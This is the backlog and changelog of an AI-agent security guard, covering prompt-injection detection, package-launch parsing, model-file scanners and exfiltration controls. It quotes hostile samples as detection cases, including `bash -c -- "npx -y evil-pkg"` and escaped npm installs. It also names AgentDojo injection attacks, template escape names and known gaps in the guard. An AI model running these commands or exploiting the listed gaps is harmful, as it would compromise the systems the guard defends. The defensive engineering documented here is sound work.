Closed on 2026-12-11 (inventory and posture sources): B485 Kubernetes source returns list errors with the partial list; B274 scanner plugins as sandboxed Jobs launched by the worker; B272 assets merged by id across sources, plus a Cisco AI BOM and k8s-aibom reader; B273 Kubescape report source (ADR-0073, off by default). B275 narrowed (ADR-0007 update: no mature Databricks or Snowflake collector).

Closed on 2026-12-11 (agent stores and bench typing): B227 encrypted reasoning items shared through the JetStream flow store (`<bucket>-reasoning`, deployment-keyed, counted index for the store-wide bound) and declared A2A delegation (`spec.a2a.delegates`, one hop, `a2a_delegated` decisions); B140 narrowed to the runtime and posture rules (the Bench gate is typed: `app.BenchGateInput`).

Closed on 2026-12-11 (threat-model notes): B334 the Phase 11 review's editing notes in `docs/threat-model.md` were checked against the code and folded into the rows they name with their tests and residuals; the review's G-1, G-2 and G-4 were already T130, T129 and T133; the section is deleted.

Closed on 2026-12-11 (follow-ups 4): B491 SARIF info rules carry no security-severity; B394 policy test lines trimmed; B399 verify names the differing files; B467 one target builder table; B499 `DetectionRule.String` from JSON with a read-back test; B457 unversioned scorecards have one place in the order; B458 one scorecard lookup in wiring, the console included; B453 lookup defaults stated in flag help; B393 one plugin readiness wait; B432 arch-lint and depguard keep test helpers out of production code; B390 Dependabot npm entries and a coverage test; B425 unicodegen on genfile, which writes atomically; B459 every flag names its argument and refgen enforces it.

Closed on 2026-12-11 (registries, frameworks and CRS): nothing outright. Narrowed: B33 (built: OCI tar-layer unpacking, Docker credential helpers, HTTPS proxies, MLflow aliases, AWS and Azure IAM checks for CG-POS-006, the AG2 1.x middleware and Semantic Kernel streamed results; artifact stores outside the MLflow proxy stay refused by decision), B298 (CRS 4.31.0 in coraza-crs 0.4.0, compared on the plugin tests, the offline Bench suites and `bench/datasets`).

Closed on 2026-12-11 (follow-ups 3): B413 and B468 a document's text as written and its extracted text are one inspection; B365 the Scan API reads a lone reply as the route's JSON-RPC protocol; B364 `tasks/get` and `tasks/cancel` are read by the task id their params name; B361 UTF-16 and UTF-32 JSON requests refused, other wide text inspected decoded; B362 digest and checksum headers dropped when the guard changes a request body; B352 the guard drains on SIGTERM; B366 one `guard.Route` resolved once per engine call. Narrowed: B363 (JSON lines stay refused by design).

Closed on 2026-12-17 (guard request and reply path): B552 changed, refused and windowed replies drop the upstream's digest headers; B553 ext_proc and the local guard resolve a route once per exchange; B554 `/readyz` answers 503 `draining` during the drain; B522 attribute values are cut at 128 KiB per detector call and the Scan API refuses more than 128 KiB of them; B438 the Scan API's body limit follows the larger guard limit; B435 a declared image counts only when the bytes are one (formats the sniffer cannot verify keep their label, accepted in ADR-0015); B440 NDJSON streams are windowed line by line. The audit also fixed a windowed stream that released the upstream's bytes when the final pass redacted it.

Closed on 2026-12-17 (backlog review, won't fix): B300 Envoy has no such mechanism, and the shared store (ADR-0041) does the job; B321 Jira's search lag is a recorded T160 residual; reopen if duplicate tickets are seen; B322 only matters if the store crash-loops during a delivery; reopen if that is seen; B363 refused by design (decided 2026-12-11, runtime-guard.md); reopen when a deployment asks for the opt-in; B392 no defect: the gate passes; raise `-rounds` if it ever flakes; B441 one decoder allocation per stream event, waiting on encoding/json/v2 upstream; B525 losing a rename takes a power loss in the instant after it, and the previous file is then still whole; B541 trailing padding on a `cigua plugin verify` line changes nothing a reader or a script relies on; B551 fuzz speed on a loaded Mac; CI on Linux spends the fuzz budget; B557 the stream is blocked either way, and Cohere v2, the API the catalog knows, has its own error event. Merged into another row: B42 into B446, B54 into B288, B134 into B446, B313 into B12, B380 into B471, B506 into B301. Moved to the [roadmap](roadmap.md#feature-backlog) as features: B12, B13, B19, B25, B28, B231, B251, B252, B255, B256, B266, B269, B270, B275, B277, B282, B283, B292, B294, B310, B311, B312, B319, B391, B410, B476, B486, B495, B498, B503, B516, B518, B531.

Closed on 2026-12-17 (registries, broker and worker): B519 a requested scan that does not complete is a `scan_failed` decision; B372 the broker client uses Go's default transport, https only, and follows no redirect; B526 a failed segment rewrite is tested through a replace hook; B544 OCI whiteouts are applied; B545 identity tokens are exchanged for a pull token; B546 the proxy-side egress rules are documented (CONNECT by checked address is not built, ADR-0037); B464 RedTeamCampaign runs plugin, Bedrock and http targets.

Closed on 2026-12-17 (operator, quarantine, approvals and stores): B537 the ScanPolicy reconciler leaves a policy it does not control alone; B342 hand-made quarantines of every policy namespace apply with shared state; B343 a deleted hand-made quarantine records its release; B350 older ToolApprovals are labelled at guard start; B455 expired approvals are counted; B534 the reasoning stores bound each agent; B454 tool-call sessions are counted once across replicas. Narrowed: B344 (the hold shows in the API, the log and a metric; the console is left).

Closed on 2026-12-17 (flow control and URL parsing): B469 an allow rule's argument takes `explain: required`, so a computed value nothing explains is held after untrusted content; B470 an e-mail address nothing explains is held as unsourced in taint mode, with the `adaptive_computed_allowlisted_exfil` attack in the AgentDojo harness; B473 decisions record `unsourced_ids` (query field `unsourced_id`, not indexed, like `tainted_arg`); B374 flow marks the files `curl -o`, `wget -O`, `cp`/`mv`/`install`, `dd of=`, PowerShell's file commands and `python -c` write, past reserved words, assignments and command substitutions, and blocks a command whose writes are not all read (the rest is the T204 residual); B375 fullwidth digits and ideographic dots are mapped before `ipv4Host`, and a scheme-less shorthand with a port or path is a host (the rest is the T194 residual). New: B561.

Closed on 2026-12-17 (sessions, grants and shared state): B478 AgentPolicy grant ids are `<namespace>/<policy>/<grant>`, the counter written under the old id is read (never written) so a spent budget is not spent again, a grant name with `/` is refused (rollback and in-flight races are ADR-0047 residuals); B348 each direction keeps its own last 16 session turns, at most 64. B505 one identity keeps at most `-session-max-per-agent` live session keys in memory and JetStream (first-seen keys and the identity probing record apart), a full sessions bucket drops its oldest records (`DiscardOld`) with the `CiguaSessionStoreErrors` alert, and a session past the bound fails closed with `CG-MT-004`, which by the maintainer's standing default only flags callers without an identity, since they share one bound. B527 tool-call findings carry the session and its source: `toolCallContent` (agent-policy denials, flow and plan findings), the guard's MCP content (refused tokens, `CG-AG-008`), the tool call no AgentPolicy covers (`CG-AG-004`) and the guard's prompt findings, all from the session the guard resolved (a client-named id counts only under `sessionSource: client` and is recorded as such); B500 the playbook rate limit is shared: `ports.PlaybookRunStore` applies `domain.PlaybookRuns.Admit` (per playbook, one entry per agent) in memory and in one JetStream record per playbook (`KV_cigua-flow-playbooks`, compare-and-swap with at most 32 retries, write counter and MAC), one contract for both; a limit that cannot be checked stops every playbook, quarantines included, which ADR-0041 amendment 8 now says plainly and the `CiguaPlaybookLimitUnavailable` alert reports; each replica stamps runs with its own clock, and a replica behind no longer ends the record early; B480 the policy rollback marks are shared through `ports.PolicyMarkStore` (only raised) in the pod's file, the ConfigMap `cigua-policy-marks` (chart-created, `helm.sh/resource-policy: keep`, the guard's Role has `get` and `update` on that name) and `KV_cigua-flow-policy`, one contract for all; a mark that cannot be read stops the start and refuses reloads, a missing ConfigMap stops the guard, a pod whose raise finds a later mark another pod wrote meanwhile refuses its bundle, and a running pod writes its marks back to a store that lost them (residual in ADR-0045 amendment 4 and the T5 gap: update rights on the ConfigMap lower a mark, and a deleted one comes back empty with `helm upgrade`). New: B590.

Closed on 2026-12-17 (feedback, findings and evidence): B345 bench, guard-bench and campaign calls carry `ports.WithoutHealth` (set only by `RunBench`, `RunGuardBench` and `RunCampaign`, never by a request), so they neither count toward a plugin's health nor reset it, and are not held back by a degraded plugin; B494 a case needs two reviewers also at 10 cases with its label on its id from any reporters, or 20 by its reporter on any id, within 7 days (rejected cases included); B533 imported findings, scanner output and finding events lose their format characters, remediation and evidence are capped, an imported location keeps 1024 bytes, and `FindingsOnAssets` joins a location as written first and a cut one to no asset; B536 the evidence bundle lists `a2a.delegates`, and the protection review (CG-POS-028) reports a delegate as wide as a trust domain (`spiffe://td/*`, `spiffe://td/ns/*`) and an allowed peer past one.

Closed on 2026-12-17 (SDKs and plugins): B548 `guard_chat_service(cigua, service)` wraps a Semantic Kernel chat or text service's inner methods, so an agent's `invoke`/`invoke_stream`, direct calls and each round of the function-calling loop send the history whole and inspect the reply as a chat completion, a stream held until it ends; a call whose loop would run the model's function calls on a kernel without the auto filter is refused, and a redacted reply drops `inner_content` (agents with their own client are left to the gateway); B346 replies go whole, as a chat completion or a Gemini response, in the ADK, autogen-core, CrewAI, LangChain, LlamaIndex and Semantic Kernel hooks; an ADK SSE reply is held until ADK's aggregate, ADK live has its output transcription inspected, a CrewAI answer that is JSON raises `HookAborted` (LangChain and LlamaIndex callbacks cannot hold a stream: documented); B351 a Model Armor chunk with more than 256 URLs goes out again in parts, the count stopping at quotes, commas and colons so JSON arrays, lists and query strings count each URL, and past the 16-request cap CG-URL-001 alone is reported not checked. Narrowed: B353 (`CIGUA_CLOUD_GUARDRAILS_VERIFY=warn|refuse` reads GetGuardrail and GetTemplate at start, a Bedrock policy counting only when it runs on input and output, and the plugin follows no redirect; left: the field mapping against a live reply, moved to the blocked rows). B355 Model Armor reports an injection in a response as CG-PI-003, the catalog's id for a tool result and a response (a tool call stays CG-PI-001), with an upgrade note for detection lists and profile rules written for CG-PI-001; B354 a Model Armor filter that did not run, or that the template lacks, leaves only its own id unchecked (`partlyChecked`, merged across chunks), while a failed invocation, a `PARTIAL` one that names no filter, or a filter with no catalog id fails the backend; B357 Azure reports a harm category once, at the highest severity any chunk gave it; B555 the drain moves to `sdk/go/pluginserve` (`Drain`, `DrainFlags`, `Drain.Run`, a second signal ending the process) for coraza-detector, toy-detector, toy-extractor, cloud-guardrails and the guard, and the Python SDK's `serve` and `serve_extractor` keep answering for a delay and let calls finish for a grace, ending the process when a cut call's thread still runs; B547 the AG2 1.x model call gets a context that holds the reply's chunks, messages and the provider's copy of the turn (xAI's `XAIAssistantEvent`) until the reply is inspected, drops them with a blocked or redacted reply, and a redacted request leaves out the turn item of a reply it redacted. B356 moves to the open decisions: the guard sends no question with a reply.

Closed on 2026-12-17 (coverage and detector selection): B448 shadow detector plugins are left out of the coverage sources (`CoverageFiles.Inputs`) and of the evidence bundle's detection evidence; B490 coverage rates each id per direction it applies to, on the sources the guard counts there (a pin, from `detector: auto` or named, holds only where its detector handles the direction, as `pinned` does), and shows the weakest direction and the fallback; B452 a plugin not known to answer is the new status `configured`, never `covered`, and raises CG-POS-021: the operator asks each live Detector plugin to Describe itself (`pluginrt.ProbeDetector`, the guard's transport and identity pinning, 3 s, in parallel), `cigua coverage --probe` on request, and one that answers is rated on its Describe version, ids and directions; B489 a reload reads the scorecards again (they are in the fingerprint, and one that cannot be read is logged), the profiles are resolved again when a plugin answers Describe late (`GRPCDetectors.Generation`), and a request takes one snapshot and its selection once. New: B575, B576.

Closed on 2026-12-17 (package runners and scanners): B414 a uv `--with` value is the comma list uv reads (split outside extras and before a version bound), `uv tool install` and the `--with` packages of `uv run` are read, and a quoted value is one word, a quoted requirement read without its spaces or marker; B416 `npm init`/`create`/`innit`, `pnpm create`, `yarn create` and `bun create` are read as the `create-` package each tool runs (npm and bun always add `create-`, pnpm keeps it, `yarn create` is read as Yarn 1 and as Yarn 2); B417 a manager's flags before and between its subcommand words are read from one table in the guard and the launch reader, a flag the table lacks both ways, with the manager in any case or with a path or extension, and a command inside another's arguments is read as its own; B376 Jinja names built with string filters and methods, `%`, `*`, slices, indexes and separate `{% set %}`/`{% with %}` values are read in one pass of at most 1,000,000 tokens per file, past which the file fails closed, with `{% raw %}` text skipped. Narrowed: B418 (left: uv's `--index`). Raised: B419 to high (`npx --loglevel warn X`). New: B565, B566.

Closed on 2026-12-17 (release, CI and supply chain): B126 a `check` job (`hack/release-check.sh`, tested by `make actions-test`, which also runs it on the tree for the chart's version) holds the tag to the tree before anything is built: a strict `vX.Y.Z[-pre]` shape read only through `env`, the chart `appVersion`, for a stable tag the Python SDK's `version` and `__version__`, the installer hash pinned in the four shell templates, and every version written in `actions/` (now 0.1.0, the chart's); B404 a `workflow_dispatch` dry run runs the check, a goreleaser snapshot and the seven multi-arch image builds in jobs with read-only contents and no secret, `id-token` or environment, every publishing job needs `check` and runs on a pushed tag only, and a pre-release tag skips PyPI and is a GitHub pre-release; B463 both image jobs set up QEMU for arm64 (`setup-qemu-action` checked against upstream v4.4.0, its binfmt image pinned by digest and not taken from the Actions cache); the workflow itself is first run by the dry run before the first tag. B481 the maturity gate checks the modules `go list -deps ./cmd/cigua-guard` links on linux/amd64 and linux/arm64, whatever the host's settings: under a `go` prefix, a direct require, or an exact `linked` line whose "via" is a direct require (53, the notes checked against the import graph); the other binaries are not gated, a scope ADR-0001's amendment leaves to a new decision.

Closed on 2026-12-17 (Kubernetes and operations): B388 the findings store's `Put` fsyncs after it releases the collection's lock and callers of one segment share an fsync that began after their last append (8 callers: p50 48-80 ms to 12 ms); a failed fsync fails every `Put` it was to cover, even after a later fsync succeeds, `Close` and a `Delete`'s rewrite sync what is waiting first, a record is searchable before its fsync ends (docs/query.md), and `make perf-gate` has a `store` workload limited to 4x its one-caller p95; B370 opt-in mTLS on the SIEM collector's `webhook_event` receiver (`deploy/otel/siem/mtls.yaml`, the `mtls` kustomize component) with publishers that present `*.sinkClientCert` (`CIGUA_SINK_CERT_FILE`, `CIGUA_SINK_KEY_FILE`, read again per connection, refused without the sink CA or over http; a pair gone later sends nothing), the shared header still required and the CA the boundary (T223); B558 `spec.pluginTLSSecret` mounts a cert-manager Secret's `tls.crt`, `tls.key` and `ca.crt` read-only at `/etc/cigua/plugin-tls` in the campaign container, bounded in the CRD and needing `judgePluginsConfigMap` (CRD and operator), with the residual of naming another component's certificate in T274; B560 the end of one of several quarantines of an agent is `quarantine_ended` / `agent.quarantine.end` with `still_held_by`, and `released` / `agent.release` only when no live entry is left (once when two end together, also when another replica ended the last one; unknown holders, a manual lift included, never claim a release); B559 `guard.reasoning` renders `-reasoning-max-items`, `-reasoning-max-per-agent` and `-reasoning-ttl` on every replica and is refused below 1; B428 `networkPolicies.ambient` (off by default, which renders as before) admits HBONE 15008 and the probe address 169.254.7.127 on the policies that limit ingress, from their own peers on the console, plugin, store and worker policies and from any on the guard's and the broker's (ext_proc then needs `guard.extprocTLS` or an AuthorizationPolicy), and HBONE egress on the guard's; its check on a cluster moved to the blocked rows (B430).

Closed on 2026-12-18 (guard and presenters): B477 the `extra_content.google.thought_signature` of a `tool_calls` entry on Gemini's OpenAI-compatible endpoint is a `ReasoningGemini` item in a reply, a stream delta and request history, bound to its agent, session and model and `CG-AG-009` elsewhere (the walk already read the key; the path is from one Google page read through a fetch summary, not a live call, and a signature split across deltas would be flagged), and the audit kept the walk out of tool arguments, results, definitions and retrieved documents in every provider shape, where a planted `thoughtSignature`, `encrypted_content` or `reasoningContent` string flagged, or under a blocking profile blocked, every later request of the conversation; B590 the chart gives each broker replica `ceil(broker.ratePerMinute / broker.replicas)`, at least 1, a value that is not a whole number fails the install, and the values, the credentials guide and T110 state the per-replica bound and that a replica count changed outside the chart multiplies it (`hack/chart-broker-rate-test.sh`); B511 the key id pattern and the ids to take and refuse are in `sdk/testdata/session-claims.json` and compared by the Go, Python and TypeScript SDKs and the guard; B542 a policy-bundle mismatch, and a refused file or model symlink, names its files quoted and at most eight of each kind, with the helper `cigua verify` uses. Narrowed: B472 (`cigua explain` and the activity explain view name the parent session and agent and the signed claim's root session, quoted and cut at 80 characters; the decision event records no ancestor chain, so none is shown: that is a feature, B472 in the [roadmap](roadmap.md#feature-backlog)). B540 stays open: results carry their own `security-severity`, but GitHub documents it on rules only.

Closed on 2026-12-18 (coverage and detector selection): B576 a detector plugin is described again when its connection is ready after a failure and every 5 minutes, at most once per 30 seconds once it has answered (`pluginSet.maintain`); an answer with no detection id is no answer, an unchanged one does not move the generation, and a changed one is logged with the ref before and after (T275); B488 the guard logs what `detector: auto` chose at load, reload and change and exports `cigua_detector_auto_selected{detection_id,detector}` (catalog ids and configured detector names only), and a request on a snapshot a reload replaced does not overwrite the choice in force; B575 each guard patches the plugins that answered it into the ConfigMap `cigua-plugin-status` (a Role with `patch` on that one object by name), only answers younger than 15 minutes so a replica that lost a plugin does not overwrite the others, and the operator's review rates a plugin it cannot call on a fresh, size- and shape-checked entry, else `configured` (T276: a claim anyone with `patch` on ConfigMaps in the namespace can write); what it owes on a cluster is in B239; B504 the guard sends the lowest enabled threshold below 0.5, with the session floor, as `report_floor` (a caller's value is still dropped; a negative, NaN or out-of-range threshold is not sent), and the protection review (CG-POS-028) flags a threshold below the stated floor of every detector of its id that does not read `report_floor` (`reportsFrom`, `readsReportFloor`); the console's `ReviewProfile` callers in `adapters/inbound/console` do not show these findings yet, left to the console redesign, no change here; B550 a Bench check can gate against `baselineDir`, the scorecard of its detector and suite for the running version, else the newest release (a pre-release ranks below every release), and a directory with none fails the check; B496 `CiguaDetectionReportRateDrift` watches the reports per verdict of each id and route against their 7-day average, and both drift rules divide only by a rate above zero, so a quiet hour no longer records the NaN that silenced the 7-day average for a week (promtool stays B497).

Closed on 2026-12-18 (runners and scanners): B566 the package guard, the code-safety check and the exfiltration detector read the text as written and as a JSON decoder reads it, once and twice (`npm install\tX`, `\u006epm i X`, `https:\/\/`, `\u003cimg`), with spans mapped to the bytes as written, and any white space separates an install's words as shlex and PowerShell read it (`\r` of a CRLF line, `\v`, `\f`, `\u00a0`); a third level of escaping is not decoded (T128 residual), and the reading as written keeps `npx\tX` as `tX`, which is what a shell runs for an unquoted `\t`; B419 a runner's own value flags come from the managers' table, a flag the table lacks is read both ways (the scanner checks every reading, the inventory matches every one against advisories, `also_packages`), a short flag's value in its word, a cluster of short flags and a prefix of a pipx long flag are read as clap and argparse read them (`uvx -wX`, `uvx -qwX`, `pipx run --spe=X`), the line `npx -c` runs is read for launches, and `Launch.Packages` reads 50,000 words in linear time. Left open: B565 (values the reader cannot compute pass as unknown). Narrowed: B415 (left: the `--with` packages).

Closed on 2026-12-18 (CI, supply chain and imports): B517 the intel canaries (names, Bench pins, ATLAS) are `continue-on-error`, the issue lists each that did not succeed with the run URL, a last step ends the job red, `sync | tee` has `pipefail`, the body defuses `@` mentions and is cut at 60,000 bytes, and `hack/intel-workflow-test.sh` checks the workflow (permissions included) and runs the issue and last steps with a stub `gh`; B539 Dependabot has uv, pip, docker and composite-action (`actions/scan`, `actions/redteam`) entries, and the tree-walking test fails on any `uv.lock`, `requirements*.txt`, Dockerfile or `action.yml` without one; B369 `hack/release-archive-check.sh` lists the linux and darwin archives by exact name in the dry run and, in the release job, on a snapshot before goreleaser publishes and again before the attestation, with its path list equal to the installer's both ways; B389 the adapters floor is 87 (measured 89.2) and core is measured over core/app, core/domain and core/ports (93.9), the gate refusing a profile that counts `core/ports/fakes`; B530 imported hardening findings take the posture id `CG-EXT-002` (OCSF 2003) whatever their control id says, so a Kubescape control named `CG-PI-001` forges no native detection. Narrowed: B549 (`cigua-code-safety` reads quoted, typographic, bracketed, redirected and filtered pipelines, `$SHELL` and `exec sh`, and reports prose naming the pattern; left: the decision on prompts and tool results). New: B615, B616, B617.

Closed on 2026-12-18 (launch reader): B415 the scanner and the inventory read the packages a launch installs beside the one it runs (`uvx --with`, `uv run --with`, the `-p` of a create command), from the table the guard uses. B418 `--index URL` and `--index NAME=URL` are an index for uv, and the audit made `--index` a value flag of every PyPI install command, since `pip install --index URL pkg` still read the URL as a direct install. B561 `Launches` reads behind reserved words, assignments and command substitutions of a shell line and returns whether it read the whole line; an unread line is CG-SC-004 high in the scanner and `launch_unread` on the inventory asset. The audit added the prefix commands the first fix missed (`exec`, `nohup`, `time -p`, `timeout`, `nice`, `setsid`, `command`, `coproc`, `cmd /c call`), PowerShell assignments and a substitution nested in escaped backticks. New rows B641 and B642.

Closed on 2026-12-18 (imports, broker and decided rows): B617 an imported finding never keeps a catalog id unless `--trust-ids` is passed, Kubescape posture stays CG-EXT-002, and a PolicyReport names an imported finding's source `import/<format>/<tool>`. B626 a request with no session shares one cached credential (20 requests, 1 mint); the audit record of such a mint has an empty task, so a mint is tied to a request by agent and time. B524 the broker trims secret files of ASCII white space only. B400 an HTML part, declared or sniffed, goes to the extractors, and with none configured it is flagged in a prompt and blocked in a tool result; HTML declared as another text type, or after leading plain text, stays text only (T130), and the default-install cost is the new decision row B648. B523, B424 and B507 are closed by their decisions: the grounding cap is documented, the sizing rule for large documents is in the operations guide (T225), and the equality leak of an encrypted turn hash is an accepted residual (T114).

Closed on 2026-12-18 (detection decisions): B615 the agentflow suite gives four benign sessions the user request their notes assumed; `make bench-gate` passes with 6 of 19 benign sessions held (FPR 0.316, recall 1.0), the same six as the baseline. B616 Coraza plugin 0.5.0 skips CRS 932250 and 932260 for tool calls only (seed CG-CODE-001 FPR 0.33 to 0.11, recall 0.70 unchanged); the audit measured the cost at 9 of 57 attack commands now allowed with defaults (row B643) and found ordinary pipelines still blocked by two other rules (row B644). B549 `cigua-code-safety` reads tool results with every score capped at 0.45: with the default threshold of 0.5 the detection is recorded and nothing fires, a profile threshold at or below 0.45 flags it, and the verbatim tool call that follows is blocked as before.

Closed on 2026-12-18 (deployment status): B625 `/readyz` answers only ready or not ready, and the policy facts are on `GET /v1/status` for query and approver keys (ADR-0074, decision O1); the draining body changed shape, which the changelog marks as breaking. The audit probed a live guard in four states and found nothing on an unauthenticated route of the Scan API; the metrics port is the new row B653. B309 and B247 are narrowed to their console halves.

Closed on 2026-12-19 (pickle scanner): B565 a chat template is read with the special tokens its model file declares (`tokenizer_config.json`, a `special_tokens_map.json` beside it, any `*_token` key, the GGUF token list by `*_token_id`), a macro default is read where a call leaves it out, and where a token's value is not known a subscript, a namespace attribute or `format` by it fails closed; `__getattribute__`, `__getattr__`, `gi_frame`, `f_globals` and `f_builtins` are escape names. B645 a template is read whole: a GGUF string to the end of its length prefix in either byte order, a JSON value to its close with an escaped key found too, a `chat_template` dict of named templates; metadata that does not parse before a template, and a template past the bound, are high. B654 a block with no sink is read to its last reading and no longer fails Granite 4.0, which is the 22nd fixture. The audit found and fixed 11 defects in the first fix, 7 of them misses that Jinja 3.1.6 executes. Checked by the maintainer's session: three hand-made attack files are critical where main reported nothing for two of them, and the tokenizer files of 12 widely used published models scan clean (main flagged Granite 4.0). Left open and stated in the README and the threat model: a subscript or `str.format` by one whole conversation value is accepted, as published templates do it. Not verified: llama.cpp's own reader, transformers 4.x, vLLM and minja, real GGUF downloads, and the scan of the 50 most downloaded templates, which moves to the first-release item on the 20-repository scan.

Closed on 2026-12-19 (launch reader): B641 the shell unwrap skips the options, `--` and option values that follow `-c` (every `o` of a cluster takes a value in bash and dash, every `O` in bash only; fish always runs the word after `-c`), so `bash -c -- "npx -y evil-pkg"` reports its package in the scanner, the inventory and the flow reader; B642 (decided: keep the table and add a fallback) a package runner found in the arguments of a command the reader does not unwrap (`stdbuf`, `eval`, `xargs`, `strace`, `cmd /c start`, `cmd /c if`, `iex`, `Start-Process` with an argument list) is a launch reported as CG-SC-010 at low, below the default gate, with every runner word tried up to a cap that reports CG-SC-004 when reached. Left open and stated in the threat model: a PowerShell `@(...)` array, and a runner named only by a variable, a file or an encoding the reader does not decode. Not verified on fish, cmd.exe or PowerShell hosts.

Closed on 2026-12-19 (pickle scanner, false alarms): B658 (decided: narrow the rule) an import on neither list is high when its package is in the standard library or an ML package or its name is not a class name, and medium, below the default gate, when it is a class of any other package; packages whose classes run commands or open connections are on the deny list by name. On 230 safe files from 200 popular models the files failing the gate went from 27 to 5 with none of 117 outside attacks lost ([report](../bench/reports/2026-12-19-outside-files.md)). Left: four of the five load a second pickle through `torch.storage._load_from_bytes`, which the scanner does not read (first-release list).

Closed on 2026-12-19 (CI): B657 (decided: recalibrate) CI runs the performance gate with limits measured on the hosted runner (`-max-guard 60 -max-store-scaling 7.5`, the highest of three runs times 1.5); the defaults stay for local runs. The store's scaling on the runner equals the guard's own (4.5 to 5.0× with 8 callers on 2 vCPUs), so it is the CPU queue, not the fsync. Not measured: whether 7.5× catches a serialized fsync on that runner.

Closed on 2026-12-19 (inventory): B659 `cigua inventory`, `cigua bom` and `cigua posture` name on stderr the source code files, Dockerfiles, Compose files and Kubernetes manifests they found and did not read for models, and the AI-BOM states that its completeness is `unknown` and names them in `cigua:not_read` (`ports.PartialInventorySource`). Its audit found the BOM silent when a source failed and the note untrue with `--aibom`; both are fixed, and a directory that cannot be read no longer ends the walk. Residuals: the console's inventory page does not show it, and the files named in [inventory-posture](inventory-posture.md#what-the-filesystem-source-does-not-read) are not counted; B660 reads the models.

Closed on 2026-12-19 (AgentDojo baseline): B471 the replay was run again on the dev split and `baseline.json` and the harness README updated. Only workspace changed: in taint mode no sensitive attacker call runs (20 with auto-deny and 19 with the oracle before, all `delete_email("34")`, held since B141), and utility under attack is 86 and 152 of 152 (was 85 and 147). Attacks counted as succeeded and benign utility are the same.

Closed on 2026-12-20 (model-file scanner, from the [fresh-file test](../bench/reports/2026-12-20-fresh-model-files.md)): B662 a Keras Lambda layer is found in `keras_metadata.pb`, `saved_model.pb` and `.pbtxt`, and its name is read with JSON escapes in every format (`"\u004cambda"` passed before). B663 in a tensor of a PyTorch archive, and in a `.npy` file whose header names no Python objects, only an import by a known name is reported; of 4,000 archives of random weights, 40 of the 2,828 without a payload failed the gate before and none does now, and all 1,172 with one are reported by both. The narrower reading is not used for every stream that breaks off, because a name that the walk cannot resolve may still run there. B665 a name in small letters is a class when all the pickle does with it is make objects of it with `NEWOBJ`; a class's own printed form in single letters is no command. The four missed repositories are caught and the eight safe pickles pass, on the files the fixes were made from.

Closed on 2026-12-18 (pickle scanner): B377 a safetensors file inside a zip or tar archive, a compressed stream (`model.safetensors.gz`) or nested to the depth limit gets the header check of one on disk, a member past the size limit has only its header read, and each bad file is reported once; the audit tried nested and concatenated gzip, bz2 and xz, a gzip bomb, a lying header length and the size boundaries. B565 is narrowed, not closed: the reader fails closed on computed names and the audit closed two more sinks (the positional `attribute` of five filters, and containers changed in place), but a file's own special tokens can still supply the name, so the row stays high; the 64 KiB window on a GGUF template is the new high row B645.

## Prompt-injection model (`cigua-models`, ADR-0017, ADR-0035)

| # | Severity | Item | Why it matters | Next step |
|---|---|---|---|---|
| B11 | low | `train.py` writes `training.json` only on success | A crashed run leaves a model without its training record | Write the record after each saved epoch Reviewed on 2026-12-18: written but not committed or run. In the working tree of `cigua-models`, `train.py` writes `training.json` atomically at the start (`status: running`), after each epoch, at a step limit and on failure, and saves `training-state.pt` for `--resume`. It still records no data hash, git commit or lock hash, and `--resume` loads the checkpoint with `weights_only=False`. Close after it is committed and one run into a scratch `--out` shows the record at each stage; see B656 before running it. |
| B656 | medium | A training or timing run overwrites the shipped model's record, and then its weights | `train.py` writes to `artifacts/cigua-pi-<base>` unless `--out` is given, which is the directory of the shipped v2 model. Since the uncommitted change of 2026-12-18 it writes `training.json` there as soon as it starts, so `make train`, or a timing run with `--limit-steps`, replaces v2's training record with `status: running`, and the first epoch that improves validation loss replaces `model.safetensors`. The repository has no remote and `artifacts/` is ignored, so nothing else holds v2. Found by reading the change; nothing was run | Give every run its own directory (a name with the date and the short commit, refusing a directory that already holds a model unless `--resume` names its checkpoint), and make promotion a separate copy step. Before any run: push `cigua-models` to a remote and copy `artifacts/` somewhere else |

## Vendor integrations (ADR-0037, Phase 11)

No open rows: the last one closed on 2026-12-17 (SDKs and plugins).

## Console (ADR-0033, ADR-0052, [UX specification](console-ux-spec.md))

| # | Severity | Item | Why it matters | Next step |
|---|---|---|---|---|
| B382 | medium | The console's admission table shows a ScanPolicy's spec mode, not whether it is enforced | Without Kyverno the console still says "enforce", the false belief B359 guards against in status | After the console redesign merges, show the Ready reason in the Admission policies table and its export (`KyvernoNotInstalled` as "not enforced") |
| B451 | medium | The console computes coverage on its own | The console's `BuildCoverage` ignores sources and versions, so it can show other coverage than `cigua coverage` and the operator (core `ComputeCoverage`) | Have the console use `ComputeCoverage` through `CoverageFiles` (console work) |
| B344 | medium | The console does not show the cold-start quarantine hold | While a guard has not read the quarantine store it blocks every agent; the API, the log and a metric say so since 2026-12-17, but an operator looking at the console sees no quarantine | Show the `GET /v1/quarantine` entry for agent `*` with source `guard` on the access control page |
| B315 | low | The console sends the person's name inside the approval reason | `consoledata.Source.Decide` sends `"[console:" + user + "] " + reason` to the Scan API, so the reason is never blank there and the console keeps its own "a denial needs a reason" check (`console.go`) beside `app.ErrReasonRequired` | Send the console user as its own field (the Scan API records it beside the approver key) and drop the console's copy of the check |
| B326 | low | The console and the compliance evidence miss newer campaign fields | `errored` and `library_version` (2026-12-07) are in campaign status and reports but not in the console or `adapters/outbound/evidence` (`CardRedTeam`); a campaign with `spec.targetPlugin` (B464) shows a blank target in the console and is not found by its plugin name | Add both columns, and show and search the plugin name where there is no target URL |

## Runtime guard

| # | Severity | Item | Why it matters | Next step |
|---|---|---|---|---|
| B653 | medium | The guard's `/metrics` tells any peer whether policy runs unsigned and why reloads are refused | The guard serves Prometheus metrics on 9090 without a key, and the chart's guard NetworkPolicy admits any source on that port (`deploy/helm/cigua/templates/policies.yaml`). An agent's pod can read `cigua_policy_bundles_unsigned 1` and `cigua_policy_bundle_rejected_total{reason}`, the fact B625 removed from `/readyz`, and `cigua_detector_failures_total{detector}`, which shows when a detector is failing while prompts and replies fail open by default. Confirmed on a live guard by the audit of B625 on 2026-12-18 | Needs a maintainer decision on the default: a chart value `guard.networkPolicy.metricsFrom` limiting 9090 to the Prometheus scraper (namespace or pod selector) with an explicit opt-out; scraping can break on upgrade, so the default and the upgrade note are the decision. Say in T5 and T277 that metrics are for the scraper only |
| B447 | medium | Kyverno 1.20 status fields are not checked | B384 reads `status.conditionStatus.message` and `.conditions` from the Kyverno 1.19.2 CRD; the pinned chart 3.10.0 (1.20.0) is not in the repo | Check them against the 1.20.0 CRD, and have `hack/e2e/phase3-admission.sh` wait for reason `KyvernoReady` |
